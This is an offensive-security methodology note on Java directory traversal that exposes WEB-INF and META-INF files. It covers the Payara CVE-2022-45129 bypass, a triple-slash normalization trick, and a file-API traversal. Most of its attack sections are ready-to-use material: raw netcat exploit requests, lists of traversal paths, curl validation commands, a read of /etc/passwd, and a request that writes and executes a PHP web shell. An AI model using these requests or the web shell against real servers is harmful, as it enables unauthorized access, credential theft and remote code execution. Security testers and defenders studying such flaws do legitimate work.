# Java Protected Directory Traversal (WEB-INF/META-INF Disclosure)

## Overview

Java EE/Jakarta EE: `WEB-INF/` and `META-INF/` protected — servlet spec requires HTTP clients never receive direct access. Path normalization flaws + routing misconfigs have repeatedly bypassed this.

Impact: sensitive config disclosure (creds, classes, deployment descriptors) P2 → full RCE P1 when write-capable file API present.

**Common targets:**

| File | Location | Contents |
|------|----------|----------|
| `web.xml` | `WEB-INF/` | Servlet config, security constraints, filters |
| `weblogic.xml` | `WEB-INF/` | WebLogic deployment, JNDI mappings |
| `context.xml` | `META-INF/` | DB connection strings, resource refs |
| `struts.xml` | `WEB-INF/` | Action mappings, results |
| `applicationContext.xml` | `WEB-INF/` | Spring beans, credentials |
| `*.properties` | `WEB-INF/classes/` | App config, API keys |
| `*.class` | `WEB-INF/classes/` | Compiled bytecode (jadx/cfr) |

---

## Indicators of Vulnerability

- `Server: Payara Micro #badassfish` (V1)
- Java app server identifiers: Tomcat, JBoss, GlassFish, Payara
- URLs with locale prefixes / unusual segments before file names
- File API endpoint accepting user `path` param
- `dirb`/Caido crawl returning 200 on `WEB-INF/web.xml`

Shodan: `product:"Payara" http.title`

---

## Variant 1: Payara Missing-Slash `startsWith()` Bypass (CVE-2022-45129)

**Affected:** Community <6.2022.1, 5.2022.4, 4.1.2.191.38; Enterprise <5.45.0. Fixed Nov 2022.

**Root cause:** `StandardContextValve.java` blocks restricted dirs via `startsWith()` only at literal `/`:
```java
requestPath.toUpperCase().startsWith("/META-INF/", 0)
requestPath.toUpperCase().startsWith("/WEB-INF/", 0)
```
Path beginning `../` not caught. App at root context → `../app/WEB-INF/web.xml` traverses up + back. Check never sees `/WEB-INF/` at position 0 → passes.

**Prerequisite:** deployed at root context (`/`).

**Detection:**
```bash
curl -sI https://target.example.com/ | grep -i server
# Server: Payara Micro #badassfish
```

**Exploit** (raw TCP — browsers normalize `../` away):
```bash
echo -e "GET ../app/WEB-INF/web.xml HTTP/1.1\r\nHost: target.example.com\r\n\r\n" \
  | nc target.example.com 8080
```

**Targets:**
```
GET ../app/WEB-INF/web.xml HTTP/1.1
GET ../app/META-INF/context.xml HTTP/1.1
GET ../app/WEB-INF/classes/... HTTP/1.1
GET ../app/WEB-INF/weblogic.xml HTTP/1.1
```

URL-encoded variant (proxies requiring leading slash):
```
GET /../app/WEB-INF/web.xml HTTP/1.1
```

**Expected:**
```http
HTTP/1.1 200 OK
Server: Payara Micro #badassfish
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
[WEB-INF/web.xml contents]
```

---

## Variant 2: Triple-Slash Normalization Bypass

Java app servers (Tomcat, JBoss, GlassFish) may expose `WEB-INF/` when URL routing encounters triple slashes + non-standard path prefix. Container normalizes path differently from access control → restriction skipped.

```
https://target.example.com/en-US///WEB-INF/web.xml
https://target.example.com/en-US///WEB-INF/web.xml.xhtml
```

**Discovery:**
```bash
dirb https://target.example.com/ /usr/share/dirb/wordlists/common.txt
```
200 on `WEB-INF/web.xml` flags issue. Run Caido active scan — ~40 additional URLs may follow same pattern.

**What gets disclosed:** Java class names + package structure, J2EE JAR library refs, `*.properties` with creds + API keys.

---

## Variant 3: Mobile/Cloud File API Traversal to RCE

**Step 1 — Confirm read:**
```http
POST /api/fileHandler HTTP/1.1
Content-Type: application/x-www-form-urlencoded

method=readFile&path=../../etc/passwd
```

**Step 2 — Write web shell:**
```http
POST /api/fileHandler HTTP/1.1
Content-Type: application/x-www-form-urlencoded

method=writeFile&path=../api/da.php&contents=<?php system($_GET['cmd']); ?>
```

**Step 3 — Execute:**
```http
GET /api/da.php?cmd=id HTTP/1.1
```

Key: `method` = operation selector — read + write share path-resolution. Encryption of uploads doesn't protect against traversal; path validation must apply before processing.

---

## Validation

```bash
curl -s "https://target.example.com/en-US///WEB-INF/web.xml"
curl -s "https://target.example.com/en-US///META-INF/context.xml"
curl -s "https://target.example.com/en-US///WEB-INF/applicationContext.xml"
curl -s "https://target.example.com/en-US///WEB-INF/classes/com/example/Config.class" -o Config.class
```

---

## Key Takeaways

- `WEB-INF/`/`META-INF/` protection relies on container enforcing restrictions — any normalization gap breaks confidentiality
- CVE-2022-45129 = missing-leading-slash flaw in `startsWith()`
- Triple-slash + locale-prefix bypasses = server-agnostic misconfig; test on any Java app
- File API → always test read AND write with identical traversal payloads — shared path-resolution = common oversight
- Standard clients/browsers normalize `../` — use netcat or Caido Replay with normalization disabled
